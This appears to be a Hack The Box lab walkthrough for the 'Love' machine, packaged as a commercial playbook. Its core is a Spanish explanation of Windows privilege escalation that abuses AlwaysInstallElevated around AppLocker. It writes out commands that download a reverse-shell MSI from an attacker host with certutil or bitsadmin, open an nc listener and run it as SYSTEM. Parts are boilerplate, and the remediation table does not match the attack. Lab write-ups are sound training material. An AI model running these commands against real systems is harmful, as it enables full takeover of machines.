# ⚡ SecLabs Playbook: Love

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Love** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Love` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

Enumeration

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

* **Observed Evidence / Output:** afba0b94679533a7dff05c3e38cb08a1

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

* **Observed Evidence / Output:** ed178fcecb8337701f730095f8930260

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

> 
> 
> 

> **Assessment Query / Target Milestone:** > # ¿Qué es AlwaysInstallElevated?
> 
> Si **ambas** claves están a `1`:
> 
> - `HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated`
> - `HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated`
> 
> cualquier **.msi** que un usuario ejecute con `msiexec` se instala con **NT AUTHORITY\SYSTEM**.
> 
> Es un “regalo” típico de privesc en Windows.
> 
> Comprueba así:
> 
> ```bash
> reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> 
> ```
> 
> Debe devolver `0x1` en ambos.
> 

> **Assessment Query / Target Milestone:** > # ¿Por qué tu primer intento fallaba?
> 
> Porque además había **AppLocker** activo. AppLocker puede limitar qué **tipos de fichero** (MSI/EXE/Script) se pueden ejecutar, **desde qué rutas** y **por qué usuarios**.
> 
> En tu caso la política permitía **MSI solo para “Phoebe” y Administrator** y **solo desde un directorio concreto** (p. ej. `C:\Administration\`).
> 
> Si ejecutas el MSI desde fuera de esa ruta, AppLocker lo bloquea **antes** de que AlwaysInstallElevated pueda elevar.
> 
> Comprueba la política efectiva:
> 
> ```powershell
> Get-AppLockerPolicy -Effective | Select -ExpandProperty RuleCollections |
>   Where-Object {$_.CollectionName -eq 'MsiAndScript'} |
>   Select -ExpandProperty Rules | Select Name,UserOrGroupSid,Condition
> 
> ```
> 
> (Ataja: `get-applockerpolicy -effective | select -expandproperty rulecollections` y busca la colección **MsiAndScript**. Ahí verás el **Path** permitido y los **usuarios**)
> 
> También puedes ver las reglas en el registro:
> 
> ```powershell
> Get-ChildItem 'HKLM:\Software\Policies\Microsoft\Windows\SrpV2\Msi' -Recurse |
>   Get-ItemProperty | Select PSChildName, User, Value, Description
> 
> ```
> 
> # Explotación paso a paso (lo que hiciste)
> 
> 1. Confirmas AIE (las dos claves a 1) y localizas la **ruta permitida** por AppLocker.
> 2. Generas un MSI malicioso (reverse shell).
>     - Con msfvenom suele valer: `f msi` (o empaquetas tu EXE en un MSI).
> 3. **Descargas/colocas el MSI dentro de la ruta permitida** (ej.: `C:\Administration\reverse.msi`).
>     
>     Opciones de descarga sin PowerShell:
>     
>     ```bash
>     certutil -urlcache -f http://LHOST:8000/reverse.msi C:\Administration\reverse.msi
>     bitsadmin /transfer j1 http://LHOST:8000/reverse.msi C:\Administration\reverse.msi
>     
>     ```
>     
> 4. Listener listo:
>     
>     ```bash
>     rlwrap nc -lvnp 4444
>     
>     ```
>     
> 5. Ejecutas con SYSTEM gracias a AIE:
>     
>     ```bash
>     msiexec /quiet /i C:\Administration\reverse.msi
>     
>     ```
>     
> 
> Si tu usuario es **Phoebe**, AppLocker te deja ejecutar desde esa carpeta, y AIE hace el resto ⇒ **shell como SYSTEM**.
> 

> **Assessment Query / Target Milestone:** > # ¿Cómo detectar esto rápido en futuras máquinas?
> 
> **Checklist exprés de Windows privesc:**
> 
> 1. **AIE**
>     
>     ```
>     reg query HKLM\...\Installer /v AlwaysInstallElevated
>     reg query HKCU\...\Installer /v AlwaysInstallElevated
>     
>     ```
>     
> 2. **AppLocker (si existe)**
>     
>     ```
>     Get-AppLockerPolicy -Effective | select -expandproperty RuleCollections
>     
>     ```
>     
>     - Localiza colección **MsiAndScript**: busca **Allow por ruta** y **usuarios**.
>     - Apunta las rutas permitidas (p. ej. `C:\Windows\Tasks\*`, `C:\Administration\*`, etc.).
> 3. **¿Puedes escribir en esa ruta?**
>     
>     ```
>     icacls C:\Administration
>     
>     ```
>     
>     Si no, intenta otras rutas Allow de AppLocker o busca otro vector.
>     
> 4. **Transferencia sin PowerShell** (por si está restringido): `certutil`, `bitsadmin`, `ftp`, `curl.exe`, `wget.exe` (si existe).
> 5. **Plan B** si el MSI sigue bloqueado:
>     - Busca **otras reglas Allow** (EXE/Script) y **LOLBINs** permitidos (msbuild, installutil, regsvr32, rundll32, etc.).
>     - WinRE/Servicios/Scheduled Tasks/Unquoted paths/Permisos débiles en binarios y carpetas.
> 

> **Assessment Query / Target Milestone:** > # ¿Por qué winPEAS no lo marcó?
> 
> - Algunas versiones sólo avisan si **ambas** claves AIE están a 1. Si una faltaba cuando lo ejecutaste, no salta.
> - En sistemas con **AppLocker Enforcement**, PEAS puede mostrar AppLocker activo pero no siempre resalta “esta ruta concreta te deja MSI para tu usuario”. Por eso conviene **mirar la política efectiva** manualmente como arriba.
> 
> # Mini-resumen para tu writeup
> 
> - **Hallazgo:** `AlwaysInstallElevated=1` en HKLM y HKCU.
> - **Restricción:** AppLocker “MsiAndScript” sólo permite a *Phoebe* y *Administrator* ejecutar MSI desde `C:\Administration\`.
> - **Acción:** genero `reverse.msi`, lo ubico en `C:\Administration\`, `msiexec /quiet /i reverse.msi`.
> - **Scan Outcome: ** shell como **SYSTEM**.

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
